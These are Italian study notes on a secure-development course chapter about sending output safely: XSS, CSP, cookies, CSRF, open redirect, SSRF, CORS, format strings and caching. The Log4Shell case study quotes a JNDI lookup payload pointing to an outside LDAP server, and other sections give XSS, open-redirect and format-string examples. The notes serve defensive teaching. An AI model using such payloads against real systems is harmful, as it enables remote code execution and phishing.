# LFD121 – Capitolo 10. Sending Output
*Inviare l'output in modo sicuro* · Parte 2 – Implementazione · Lezione: **Sending Output Securely**

> Fonte: [OpenSSF – LFD121, sezione "Sending Output"](https://github.com/ossf/secure-sw-dev-fundamentals/blob/main/docs/lfd121.md#sending-output) (CC-BY 4.0). Riassunto e traduzione miei.
> Lab: [xss](https://best.openssf.org/labs/xss.html) · [csp1](https://best.openssf.org/labs/csp1.html) · [format-strings](https://best.openssf.org/labs/format-strings.html)

## Obiettivi
1. Inviare l'output in modo sicuro.
2. Contrastare il **Cross-Site Scripting (XSS)**.
3. Usare gli **header HTTP di hardening**, in particolare la **CSP**.
4. Prevenire altre vulnerabilità web legate all'output: cookie, CSRF, open redirect, SSRF, CORS.
5. Usare in modo sicuro **format string e template**.
6. Ridurre l'**information exposure**, la cache dei dati sensibili e i **side channel**.

## In breve
- **Minimizza le informazioni** mostrate agli utenti non fidati: niente numero di versione prima del login; "login failed" generico; password nascoste; niente commenti nel codice inviato. Dettagli nei **log**.
- **Dichiara MIME type e charset** (UTF-8): non far indovinare il browser.
- **GET e HEAD non devono avere effetti permanenti.** Per le modifiche usa POST, PUT, DELETE.
- **XSS** (CWE-79, #2 nella CWE Top 25): **framework con auto-escaping** (React JSX, Rails ERB, Jinja). Escape HTML `& < > " '`. Per l'HTML ammesso, libreria con allowlist.
- **CSP** = difesa in profondità: `default-src 'self'` (niente inline né eval); `frame-ancestors 'none'` contro il clickjacking.
- **Altri header**: `X-Content-Type-Options: nosniff`, `X-Frame-Options`, **HSTS**. Attenzione al **newline negli header** (header splitting).
- **Cookie di sessione**:
  - flag **Secure, HttpOnly, SameSite=Lax/Strict**;
  - ID da almeno **128 bit** generato con **CSPRNG**;
  - **nuovo ID a ogni login** (contro la session fixation);
  - logout che **funziona davvero**.
- **CSRF**: token anti-CSRF del framework + SameSite. È diventato raro grazie ai **default sicuri**.
- **Open redirect** (CWE-601): mappa ID → URL lato server, o allowlist.
- **`target` con nome** verso altri siti → `rel="noopener"`.
- **SSRF** (OWASP #10): limita gli URL costruiti con dati non fidati (solo https, niente porte né userinfo).
- **CORS**: rilassa la same-origin policy. Attenzione ad `Allow-Credentials`; `Vary: Origin`.
- **Format string e template**: **l'utente non fidato non deve controllare il formato** (C `printf %n`, **Log4Shell**).
- **Niente cache dei dati sensibili** (`Cache-Control: no-store`). **Side channel**: timing, cache, consumo di energia, data remanence.

---

## 1. Introduzione all'output
Tutto ciò che vale per chiamare altri programmi (sanitize, escape, normalize) vale anche per l'output.

### Minimizzare le informazioni
- **Prima dell'autenticazione, il meno possibile**, e niente **numero di versione**: chi non aggiorna annuncerebbe agli attaccanti di essere vulnerabile.
- **Login fallito**: di' che è fallito, **non perché**. Mai "password *quasi* corretta".
- **Password non visibili** (`type="password"`), contro lo shoulder surfing e le registrazioni video.
- **Dati sensibili** in una pagina separata o dietro un pulsante mostra/nascondi, **nascosti per default**.
- **Pochi commenti** nel codice inviato al client (la minificazione JS aiuta).

### Output e DoS
Un attaccante può **rifiutare o leggere lentissimamente** l'output e bloccare il programma.
- **Rilascia i lock** prima di rispondere.
- **Timeout** sulle scritture di rete.
- Misura il tempo trascorso e interrompi se è sospettosamente lento.
- L'I/O asincrono è meno vulnerabile, ma non immune.

### Convenzioni HTTP
- **GET e HEAD** servono solo a leggere, **senza effetti permanenti**: un GET parte con un semplice clic su un link. Per comprare, vendere o cancellare usa **POST, PUT, DELETE**.

### Dire al destinatario come interpretare l'output
- **MIME type** esplicito.
- **Charset** esplicito, di solito **UTF-8**: meglio nell'header HTTP (`charset`), altrimenti `<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">`.
- Altrimenti l'attaccante può indurre il browser a **indovinare male**.
- Più in generale: **fai l'escape dell'output** influenzabile dall'attaccante.

---

## 2. Cross-Site Scripting (XSS) 
- **Cos'è**: l'attaccante inserisce dati in una pagina valida che il browser interpreta come **codice** (es. `<script>do_something_malicious();</script>`). Si abbrevia XSS perché "CSS" indica già i fogli di stile.
- Il browser **presume** che tutto ciò che riceve sia voluto dal mittente.
- **Chi viene attaccato**: il **browser** (l'utente). **Dov'è il bug**: nel **codice del mittente** (il server).
- **Tre varianti**:
  | Tipo | Meccanismo |
  |---|---|
  | **Persistent (stored)** | il payload viene salvato nel DB (es. un commento) e servito agli altri utenti |
  | **Reflected** | il payload sta nella richiesta (di solito nell'URL) e viene subito **rimandato** indietro |
  | **DOM-based** | il client invia il payload a se stesso tramite DOM e JavaScript |
- **CWE-79**, CWE Top 25 **#2** (2019 e 2021) · rientra in OWASP 2021 **#3 Injection**.

### Soluzione: escape dell'output
- **Escape HTML standard**:
  | Originale | Escape |
  |---|---|
  | `&` | `&amp;` |
  | `<` | `&lt;` |
  | `>` | `&gt;` |
  | `"` | `&quot;` |
  | `'` | `&#39;` o `&apos;` |
  - Valgono **solo per l'HTML**: URL e header HTTP hanno regole proprie.
- **Fare l'escape a mano richiede di essere perfetti**: con il 99,9% di correttezza su 1.000 punti di output, sei **vulnerabile**.
- **Soluzione migliore: un framework o una libreria con auto-escaping.** Il template è fidato e passa così com'è; i dati vengono escapati di default.
  - **React** (JSX), **Ruby on Rails** (ERB), **Flask/Jinja**, e molti altri.
  - Scegli **solo** framework che fanno l'escape HTML **di default**.
- **Se devi lasciar passare dell'HTML** (es. `<i>`): la logica diventa complessa (tag accoppiati, annidamento, attributi). Spesso gli sviluppatori lasciano passare **troppo**. Usa librerie **già pensate** per ammettere solo un'allowlist.
- **URL dentro l'HTML**: hanno regole di escape diverse. Formato `scheme:[//authority]path[?query][#fragment]`: si codifica in UTF-8, poi `%hh` per tutti i byte tranne quelli sicuri (`A-Z a-z 0-9 . - * _`). (`URLEncoder` di Java trasforma lo spazio in `+`, altri in `%20`.)
- **Alternative e supporti**:
  - **wrapper** che fa escape **e** output insieme. No: `SendOutput(EscapeHTML(data))` → prima o poi qualcuno scrive `SendOutput(data)`;
  - **filtro dell'input severo** (niente `& < > " '`): utile come hardening, **ma non basta** (O'Malley ha bisogno dell'apostrofo);
  - **cookie `HttpOnly`**: hardening leggero, gli script non leggono il cookie;
  - **CSP**: limita i danni quando si commette un errore.

---

## 3. Content Security Policy (CSP)
- **Cos'è**: dice al browser cosa è consentito. Non previene la maggior parte degli attacchi, ma rende molte vulnerabilità **più difficili da sfruttare** e ne **riduce l'impatto** (**difesa in profondità**).
- **Come si invia**:
  - header HTTP `Content-Security-Policy`;
  - in alternativa `<meta http-equiv="Content-Security-Policy">`, il prima possibile nella pagina (peggio, perché il parsing è già iniziato).
- **Funzione chiave**: controllare **quali script possono girare**. Separa codice e dati, applica il least privilege.
```
Content-Security-Policy: default-src 'self';
```
  - Risorse (script, stili) **solo dal proprio sito**; **niente script o stili inline né `eval`**.
  - Richiede di spostare JS e CSS in **file separati**. È una buona pratica comunque, e un XSS non riesce più a iniettare script facilmente.
- **Rilassare la policy con giudizio** (least privilege):
  1. policy restrittiva sul maggior numero possibile di pagine, rilassata solo dove serve;
  2. consentire **siti esterni specifici** (attenzione alla privacy: vedono IP e accessi);
  3. consentire **hash specifici** di script inline (`'sha256-…'`), come passaggio intermedio.
- **`frame-ancestors`** contro il **clickjacking** (il clic dell'utente "dirottato" tramite frame): `'none'` se non usi frame, `'self'` se li usi.

## 4. Altri header HTTP di hardening
| Header | Valore | Scopo |
|---|---|---|
| **X-Content-Type-Options** | `nosniff` | il browser non deve indovinare il MIME type |
| **X-Frame-Options** | `DENY` / `SAMEORIGIN` | anti-clickjacking (superato da `frame-ancestors`, ma serve per Internet Explorer) |
| **Strict-Transport-Security (HSTS)** | `max-age=31536000` | **solo HTTPS** per i prossimi N secondi (qui un anno) |
- Per verificarli: **securityheaders.com**.
- **HTTP header splitting**: se dati dell'attaccante finiscono in un header con un **newline**, il resto diventa un header controllato dall'attaccante (HTTP/1.1 e 2). **Valida.**

---

## 5. Cookie e sessioni di login
### Attributi dei cookie
- **Scadenza**: senza scadenza = **session cookie** (sparisce alla chiusura del browser); con scadenza = **cookie permanente**.
- **`Secure`**: inviato **solo via HTTPS**.
- **`HttpOnly`**: **invisibile a JavaScript**.
- **`SameSite`**:
  - `None`: sempre inviato;
  - `Lax`: inviato da altri siti solo per i **GET** di navigazione (è il **default moderno**);
  - `Strict`: solo dal proprio sito.
  - Imposta **almeno `Lax`**.
- I **tracking cookie** (`SameSite=None`, lunga scadenza) sono un problema di privacy, regolato da leggi sul consenso.

### Sessioni (session id in un cookie)
1. **Session id imprevedibile**:
   - almeno **128 bit casuali**;
   - generato con un **CSPRNG** (No: `random()` o "ultimo id + 1");
   - trasmesso **cifrato**: flag `Secure` e sempre HTTPS.
2. **Attributi sicuri**: `HttpOnly`; meglio session cookie, o cookie permanenti di **pochi giorni** al massimo.
3. **Login e logout corretti**:
   - **Nuovo session id a ogni login**, senza mai riusare quello esistente. Altrimenti → **session fixation**. **CWE-384**.
   - **Logout che funziona davvero**: invalida la sessione **sul server** (rimuovi il record) e cancella il cookie nel browser.
   - **Logout automatico** delle sessioni inattive.
- Di solito se ne occupa il framework: **verifica** che lo faccia bene.

## 6. CSRF / XSRF 
- **Cos'è**: l'attaccante induce il browser dell'utente (già loggato, es. in banca) a inviare una richiesta al server, che la esegue come se fosse voluta dall'utente.
- > **XSS inganna il client** (sfrutta la fiducia dell'utente nel server) · **CSRF inganna il server** (sfrutta la fiducia del server nel client).
- **Contromisure**:
  1. **Token CSRF** segreto per utente in ogni form e URL con effetti collaterali, verificato dal server. È integrato in quasi tutti i framework: non disattivarlo.
  2. **Cookie `SameSite=Lax/Strict`**: una richiesta originata da un altro sito non porta il cookie di sessione.
  3. **Protezioni tradizionali aggiuntive**: logout per inattività; **conferma con nuova autenticazione** per le azioni pericolose (cancellare l'account, bonifici).
- **Lezione**: il CSRF è diventato raro grazie ai **default sicuri** di framework e browser. Si possono eliminare **intere classi** di vulnerabilità.
- **CWE-352**. Uscito dalla OWASP Top 10 2017 proprio grazie ai framework.

## 7. Open redirect e forward 
- **Open redirect**: es. `https://bank.example.com/redirect?url=https://attacker.example.net`. L'utente vede un dominio fidato e finisce su quello dell'attaccante: un **phishing più convincente**.
- **Forward**: l'app inoltra la richiesta a un'altra sua parte, che la scambia per **interna** e le concede privilegi indebiti.
- **Contromisure (OWASP)**:
  1. evita redirect e forward;
  2. non usare un URL dell'utente come destinazione;
  3. l'utente fornisce un **ID o token**, mappato **lato server** sull'URL (attenzione all'enumerazione degli ID);
  4. se serve l'input, verifica che sia valido e **autorizzato**;
  5. **allowlist** di URL o host fidati.
- Il problema non è il redirect, ma il redirect **non validato**.
- **CWE-601**.

## 8. `target` HTML e `window.open()`
- `target="_blank"` **non è più un problema**: i browser moderni aggiungono `noopener`.
- **C'è ancora rischio se valgono tutte e tre le condizioni**:
  1. usi `<a target="nome">` o `window.open()` con un **target con nome**;
  2. la pagina caricata viene da un sito **non del tutto fidato**;
  3. il nome **non** è `_self`, `_blank`, `_parent` o `_top`.
- **Il problema**: la nuova pagina ottiene `window.opener` e può **manipolare la scheda d'origine**, per esempio `window.opener.location.href = newURL` (**tabnapping**).
- Evita i target con nome verso siti esterni, oppure aggiungi **`rel="noopener"`**.
- `noreferrer` serve solo se hai allentato la referrer policy predefinita (`strict-origin-when-cross-origin`). Si può scrivere `rel="noopener noreferrer"`.

## 9. SSRF (Server-Side Request Forgery) 
- **URI** (RFC 3986): `scheme:[//authority]path[?query][#fragment]`, con authority `[userinfo@]host[:port]`.
- **Cosa può fare un URL dell'attaccante**:
  - usare **schemi** inattesi: `file:`, `gopher:` (confusione di protocollo);
  - puntare a un **host** inatteso, anche **il server stesso** o la rete interna;
  - specificare **userinfo** e una **porta qualsiasi**;
  - codificare caratteri per eludere i controlli.
- **SSRF** = il server viene indotto a fare richieste verso URL controllati male.
- **Non costruire URL con dati non fidati.** Se devi: **limita al massimo** gli URL possibili (solo `https:`, niente porte né userinfo, host da allowlist).
- **OWASP 2021 #10** · **CWE-918**.

## 10. Same-Origin Policy e CORS
- **Same-origin policy**: il JavaScript nel browser può interagire **solo con la stessa origine**.
  - **Origine = schema + host + porta**: `https://example.com/foo` e `/bar` hanno la stessa origine (https, 443, example.com).
  - Senza questa regola, uno script malevolo potrebbe inviare dati privati ovunque o attaccare altri siti.
- **CORS** (*Cross-Origin Resource Sharing*): il server dichiara **quali origini** possono accedere a **quali risorse** e con **quali metodi**. Si usa con `XMLHttpRequest` e `fetch` cross-origin.
- **Simple request**: una sola interazione. Vale se:
  - il metodo è GET, HEAD o POST;
  - ci sono solo header automatici o *safelisted*;
  - il `Content-Type` è `x-www-form-urlencoded`, `multipart/form-data` o `text/plain`.
  - Il browser invia `Origin`, il server risponde con `Access-Control-Allow-Origin` (`*` = tutti).
- **Preflighted request**: prima un `OPTIONS` ("è sicuro inviarla?"), poi la richiesta vera. Ha più latenza: quando puoi, preferisci le simple request.
- **Credenziali** (cookie): non vengono inviate per default. Con il flag apposito il server deve rispondere `Access-Control-Allow-Credentials: true`.
  - È **molto rischioso**: meglio **non usarlo**, o con origini **strettissime**.
- **Dati pubblici e invariabili** → `Access-Control-Allow-Origin: *` va bene.
- **Risposte che variano in base all'origine** → aggiungi **`Vary: Origin`** per non far trapelare dati tra origini (tramite la cache).

## 11. Format string e template
- Sistemi di formattazione e template: potenti, e utili **contro** l'XSS con l'auto-escape.
- **Non lasciare il controllo del formato o del template a utenti non fidati**: alcuni sistemi **eseguono codice** o rivelano dati; anche gli altri possono produrre output fuorviante o enorme.
- **C è particolarmente pericoloso**: `printf()`, `fprintf()`, `snprintf()`, `syslog()`, `setproctitle()` presumono che il formato sia fidato. Con un formato controllato dall'attaccante:
  - output lunghissimo → buffer overflow;
  - **lettura di memoria arbitraria**;
  - **`%n`** → **scrittura di memoria arbitraria**.
  - Da controllare le funzioni che iniziano con `err` o `warn`, contengono `log` o finiscono con `printf`.
- **L'utente non fidato non deve fornire il formato.** Se serve: solo formati ammessi (validati), o librerie pensate per template non fidati. Fai in modo che l'output arrivi solo allo stesso utente.
- **i18n / l10n** (`gettext()`): va bene che il **locale** (fornito dall'utente) **scelga** tra formati che sono tutti fidati.

> **Caso reale – Log4Shell (CVE-2021-44228)**
> - **log4j 2.x** (Java), usato ovunque: iPhone, Tesla, la chat di Minecraft.
> - Con il *lookup substitution* attivo, un messaggio di log come `${jndi:ldap://45.83.193.150:1389/Exploit}` faceva **caricare ed eseguire codice da un server LDAP**.
> - Il progetto aveva **quasi 8.000 test**, ma tutti verificavano che le funzioni *volute* funzionassero; **nessuno** verificava che quelle *indesiderate* non funzionassero.
> - **Lezione**: l'utente non fidato non deve controllare il formato dell'output, e servono **test negativi**.

## 12. Minimizzare il feedback (information exposure) 
- Una richiesta privilegiata **riesce o fallisce**; sul perché del fallimento di' il minimo. **I dettagli vanno nei log di audit.**
- **Esempi**:
  - niente **versione** prima dell'autenticazione;
  - **password nascosta** durante l'inserimento (al massimo l'ultimo carattere). L'icona "occhio" va bene, perché è una scelta esplicita dell'utente;
  - login fallito → "**username o password errati**", senza dire quale dei due;
  - **registrazione o reset password**: non rivelare se l'email **esiste già** o **non esiste** (eviterebbe l'enumerazione degli account);
  - niente dati sensibili mostrati se non servono in quel momento;
  - **niente stack trace** agli utenti non fidati.
- **Implementa i log di audit presto**: servono anche per il debug e tolgono la tentazione di mostrare troppo all'utente.
- Permessi e namespace chiari, perché nessuno riceva dati che non gli spettano.
- **CWE-200** *Exposure of Sensitive Information to an Unauthorized Actor*.

## 13. Non mettere in cache i dati sensibili
- Servi i dati molto sensibili da **poche pagine dedicate** e **disattiva la cache** su server (memcached, Redis), client e proxy.
```
Cache-Control: no-cache, no-store, must-revalidate
Pragma: no-cache
Expires: 0
```
  - Per i soli browser moderni basta: `Cache-Control: no-store, must-revalidate`.
- Nel 2017 il **70%** dei siti finanziari, sanitari, assicurativi e di utility testati usava solo meccanismi **non standard** (di Internet Explorer) e **non** impediva la cache. **Usa le interfacce standard** per le funzioni di sicurezza.

> **Caso reale – ChatGPT (2023)**
> 1. Un bug nella libreria **Redis** (richieste annullate che corrompevano la connessione) mostrava ad **altri utenti** nome, email, indirizzo di pagamento, ultime 4 cifre e scadenza della carta.
> 2. Un problema diverso: un link costruito ad arte faceva **mettere in cache sulla CDN un access token**, consentendo di **prendere il controllo dell'account**.

## 14. Side-channel attack
- **Cos'è**: si ottengono informazioni sfruttando **come** è implementato il software, non un difetto dell'algoritmo.
  - **Timing**: si misurano i tempi, anche via rete con la statistica.
  - **Cache**: monitoraggio della cache su hardware condiviso (cloud).
  - **Power monitoring**: consumo elettrico.
  - **Data remanence**: dati letti dopo una cancellazione presunta.
- **Bersaglio tipico: la crittografia**. Le librerie crittografiche devono essere progettate contro questi attacchi.
- **Contromisure**: eliminare la **condivisione** (hardware dedicato, **single-tenant**), rendere difficile misurare il consumo.
- Oggi sono **meno comuni**: prima elimina XSS, buffer overflow e simili. Gli attaccanti non si scomodano se ci sono vulnerabilità più facili.

---

## Quiz del corso (dal testo)

Prova a rispondere prima di aprire la soluzione.

<details><summary><b>4.1</b> Inutile indicare tipo ed encoding al browser, tanto li indovina?</summary>
<b>Falso</b> — <i>Perché:</i> gli attaccanti costruiscono dati apposta per ingannare le euristiche</details>

<details><summary><b>4.2</b> Un framework con auto-escaping è tra le difese migliori contro l'XSS?</summary>
<b>Vero</b> — <i>Perché:</i> fare l'escape a mano di ogni frammento è impraticabile</details>

<details><summary><b>4.3</b> CSP senza inline e JS solo da posizioni fidate riduce l'impatto dell'XSS?</summary>
<b>Vero</b></details>

<details><summary><b>4.4</b> Header come HSTS aiutano l'hardening?</summary>
<b>Vero</b></details>

<details><summary><b>4.5</b> Riusare il session id quando l'utente fa di nuovo login?</summary>
<b>Falso</b> — <i>Perché:</i> va creata una nuova sessione (session fixation)</details>

<details><summary><b>4.6</b> Il CSRF è meno comune grazie alle contromisure di framework e browser?</summary>
<b>Vero</b> — <i>Perché:</i> i default sicuri eliminano intere classi di vulnerabilità</details>

<details><summary><b>4.7</b> Un redirector va bene se l'URL è sanificato per ammettere solo URL fidati?</summary>
<b>Vero</b> — <i>Perché:</i> il problema è il redirect <b>non validato</b></details>

<details><summary><b>4.8</b> Link verso altri siti con <code>target="new_window"</code> → serve <code>rel="noopener"</code>?</summary>
<b>Vero</b></details>

<details><summary><b>4.9</b> Gli URL sono solo indirizzi, non serve validarli?</summary>
<b>Falso</b> — <i>Perché:</i> rischio SSRF</details>

<details><summary><b>4.10</b> Affermazioni vere sui formati — (a) non far controllare il formato agli utenti non fidati · (b) C presume che il formato sia fidato · (c) "i sistemi di formattazione sono rari"</summary>
<b>(a) Vero, (b) Vero, (c) Falso</b></details>

<details><summary><b>4.11</b> Mostrare lo stack trace a un utente di rete non fidato?</summary>
<b>Falso</b> — <i>Perché:</i> i dettagli vanno nei log</details>

---

## Da ricordare
1. **Mostra il minimo** (niente versione, "login failed" generico, niente stack trace); i dettagli vanno nei **log**. (CWE-200)
2. **MIME e charset espliciti**; **GET senza effetti permanenti**; timeout e lock rilasciati presto.
3. **XSS** (CWE-79, #2): **framework con auto-escaping**; escape `& < > " '`; HTML ammesso solo tramite libreria con allowlist; gli URL hanno escape propri.
4. **CSP `default-src 'self'`** (niente inline né eval) + **`frame-ancestors 'none'`**. Header: **nosniff**, X-Frame-Options, **HSTS**. Attenzione al newline negli header.
5. **Cookie**: `Secure`, `HttpOnly`, `SameSite=Lax/Strict`. **Session id ≥128 bit da CSPRNG**, **nuovo a ogni login** (CWE-384), logout vero lato server.
6. **CSRF** (inganna il server) vs **XSS** (inganna il client): token + SameSite.
7. **Open redirect** → ID mappato lato server o allowlist (CWE-601). **`target` con nome** → `rel="noopener"`.
8. **SSRF** (OWASP #10): solo https, niente porte né userinfo, host da allowlist.
9. **CORS**: evita `Allow-Credentials`; `*` solo per dati pubblici; `Vary: Origin`.
10. **Format string**: mai controllati dall'utente (`printf %n`); **Log4Shell** → servono test negativi.
11. **Niente cache** dei dati sensibili (`Cache-Control: no-store`, standard). **Side channel**: timing, cache, energia, remanence.

## Domande di ripasso
<details><summary>Quali sono i tre tipi di XSS?</summary>
Persistent o stored (salvato nel DB e servito ad altri), reflected (rimandato subito dalla richiesta, spesso dall'URL), DOM-based (il client si auto-inietta il payload tramite DOM e JS).</details>

<details><summary>Perché fare l'escape a mano dell'output non basta e cosa si fa invece?</summary>
Bisognerebbe essere perfetti in ogni punto di output, anche dopo ogni modifica. Si usa un framework o motore di template con auto-escaping di default, più la CSP come difesa in profondità.</details>

<details><summary>Che cosa fa Content-Security-Policy: default-src 'self'?</summary>
Permette di caricare risorse (script, stili…) solo dalla stessa origine e vieta script e stili inline ed eval. Un XSS non riesce quindi a eseguire facilmente codice iniettato.</details>

<details><summary>Quali requisiti deve avere un session id e cosa succede al login?</summary>
Almeno 128 bit da un CSPRNG, trasmesso solo via HTTPS (flag Secure), cookie HttpOnly e SameSite. A ogni login va generato un nuovo id (contro la session fixation), e il logout deve invalidarlo lato server.</details>

<details><summary>Che differenza c'è tra XSS e CSRF?</summary>
L'XSS inganna il client: il browser esegue codice malevolo arrivato da un sito fidato. Il CSRF inganna il server: esegue una richiesta che il browser dell'utente loggato ha inviato su istigazione di un altro sito.</details>

<details><summary>Perché Log4Shell è un esempio di format string/template injection?</summary>
I dati dell'utente finiti nei log venivano interpretati come espressioni (${jndi:ldap://…}) e facevano caricare ed eseguire codice remoto. L'utente controllava di fatto il formato dell'output, e nessun test verificava che la funzione indesiderata non funzionasse.</details>

<details><summary>Perché non mostrare il numero di versione prima del login?</summary>
Chi non ha aggiornato annuncerebbe agli attaccanti di essere vulnerabile. Prima dell'autenticazione si mostra il meno possibile; i dettagli vanno nei log.</details>

<details><summary>Perché GET e HEAD non devono avere effetti permanenti?</summary>
Perché browser, proxy e crawler li possono ripetere, precaricare o mettere in cache, e perché un link o un'immagine su un altro sito li possono attivare (aprendo la strada al CSRF). Per le modifiche usa POST, PUT o DELETE.</details>

<details><summary>Codice (template): <code>&lt;div&gt;Ciao {{ name | safe }}&lt;/div&gt;</code>. Che rischio c'è?</summary>
<code>safe</code> disattiva l'auto-escaping: se <code>name</code> contiene <code>&lt;script&gt;</code>, viene eseguito. È XSS (CWE-79). Lascia attivo l'auto-escaping e, se serve HTML, filtralo con una libreria ad allowlist.</details>

<details><summary>Quali flag deve avere un cookie di sessione e cosa fa ciascuno?</summary>
<b>Secure</b>: inviato solo su HTTPS. <b>HttpOnly</b>: non leggibile da JavaScript (limita il furto via XSS). <b>SameSite=Lax/Strict</b>: non inviato nelle richieste cross-site (contro il CSRF).</details>

<details><summary>Codice: <code>/logout?next=https://...</code> reindirizza all'URL ricevuto. Che vulnerabilità è e come la correggi?</summary>
<b>Open redirect</b> (CWE-601): un attaccante usa il tuo dominio per mandare le vittime su un sito di phishing. Usa un ID mappato lato server su URL fissi, oppure un'allowlist di destinazioni.</details>

<details><summary>Un servizio scarica l'anteprima di un URL fornito dall'utente. Che attacco devi considerare e come lo limiti?</summary>
<b>SSRF</b> (OWASP #10): l'attaccante fa contattare al server indirizzi interni (es. il servizio dei metadati del cloud). Limita gli URL: solo https, host da allowlist, niente porte né userinfo, e blocca gli indirizzi interni.</details>

<details><summary>Perché <code>Access-Control-Allow-Origin</code> che riflette qualsiasi origine insieme ad <code>Allow-Credentials: true</code> è pericoloso?</summary>
Qualsiasi sito può fare richieste autenticate con i cookie dell'utente e leggerne le risposte, aggirando la same-origin policy. <code>*</code> va usato solo per dati pubblici, senza credenziali; aggiungi <code>Vary: Origin</code>.</details>

<details><summary>Codice C: <code>printf(user_input);</code>. Cosa c'è che non va?</summary>
L'utente controlla la format string: con <code>%x</code> legge lo stack, con <code>%n</code> scrive in memoria. Si scrive <code>printf("%s", user_input);</code>.</details>

<details><summary>Come eviti che i dati sensibili restino nelle cache e quali side channel esistono?</summary>
Header <code>Cache-Control: no-store</code>. Side channel: tempi di risposta (timing), cache della CPU, consumo di energia, dati che restano in memoria o su disco (data remanence).</details>

## Collegamenti
- Separare dati e controllo (CSP), hardening → [04](04-secure-design-principles.md)
- Validazione dell'input HTML, authn → [07](07-input-validation.md)
- Injection, logging → [09](09-calling-other-programs.md)
- Web application scanner → [12](12-verification.md) · CSPRNG, TLS, side channel crittografici → [14](14-cryptography.md)
